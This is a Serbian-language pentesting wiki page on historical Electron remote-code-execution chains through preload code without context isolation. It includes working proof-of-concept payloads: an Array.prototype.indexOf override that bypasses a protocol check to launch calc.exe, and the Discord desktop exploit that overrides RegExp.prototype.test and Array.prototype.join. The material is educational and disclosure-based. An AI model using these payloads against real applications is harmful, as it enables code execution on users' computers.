# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>RCE u Electronu preko preload koda zbog izolacije konteksta

{{#include ../../banners/hacktricks-training.md}}

Ovo su **istorijski lanci** u kojima je preload kod delio JavaScript intrinzične vrednosti ili privilegovane API-je sa sadržajem renderera koji kontroliše napadač. Kada je izolacija konteksta omogućena, preload i stranica obično imaju odvojena JavaScript okruženja, pa izmene prototipova na stranici ne utiču automatski na preload objekte. Proverite lanac u odnosu na tačnu verziju Electron-a/aplikacije i implementaciju mosta.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Primer 1

Primer sa [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>

Ovaj kod otvara http(s) veze u podrazumevanom pregledaču:

![RCE u Electronu preko preload koda zbog izolacije konteksta - Primer 1: Ovaj kod otvara http(s) veze u podrazumevanom pregledaču](<../../images/image (768).png>)

U pogođenoj istorijskoj aplikaciji, navigacija do lokalne datoteke, kao što je `file:///C:/Windows/System32/calc.exe`, mogla je da stigne do putanje za pokretanje u operativnom sistemu; namera je bila da se to spreči pomoću `SAFE_PROTOCOLS.indexOf`.

Zato je napadač mogao da ubaci ovaj JS kod putem XSS-a ili proizvoljne navigacije stranice:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

Pošto poziv funkcije `SAFE_PROTOCOLS.indexOf` uvek vraća 1337, napadač može da zaobiđe zaštitu i pokrene kalkulator. Konačni exploit:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Pogledajte originalne slajdove za druge načine pokretanja programa bez upita za dozvolu.<sup>[[1]](#references)</sup>

Istorijski Discord lanac razmatrao je i učitavanje UNC putanje u stilu `file://127.0.0.1/electron/rce.jar` kao još jedan mogući put do izvršavanja; proverite da li je ta putanja dostupna na tačnoj verziji Windows-a/Electron-a.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Primer 2: RCE u aplikaciji Discord

Primer sa [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>

Prilikom provere preload skripti, otkrio sam da Discord izlaže funkciju web-stranici, koja omogućava pozivanje nekih dozvoljenih modula putem `DiscordNative.nativeModules.requireModule('MODULE-NAME')`.\
Ovde nisam mogao da koristim module koji se mogu direktno upotrebiti za RCE, kao što je modul _child_process_ , ali sam **pronašao kod u kojem se RCE može postići zamenom ugrađenih JavaScript metoda** i ometanjem izvršavanja izloženog modula.

Sledi PoC. Uspeo sam da potvrdim da se aplikacija **calc** **pokreće** kada p**ozovem funkciju `getGPUDriverVersions`** , definisanu u modulu „_discord_utils_“, iz DevTools-a, uz **zamenu metoda `RegExp.prototype.test` i `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

Funkcija `getGPUDriverVersions` pokušava da pokrene program pomoću biblioteke „_execa_“, ovako:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Obično _execa_ pokušava da pokrene „_nvidia-smi.exe_“, navedenu u promenljivoj `nvidiaSmiPath`, međutim, zbog zamenjenih metoda `RegExp.prototype.test` i `Array.prototype.join`, **argument se zamenjuje vrednošću „**_**calc**_**“ u _execa**_**-ovoj internoj obradi**.

Konkretno, na argument se utiče tako da se zameni kroz putanje za razrešavanje komande i obradu argumenata u istorijskom parseru `cross-spawn`.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Electron: Iskorišćavanje nedostatka izolacije konteksta - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [RCE u Discord Desktop aplikaciji](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — izolacija konteksta](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Revizija parsera `node-cross-spawn` i tačne putanje korišćene u lancu (redovi 36–55)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
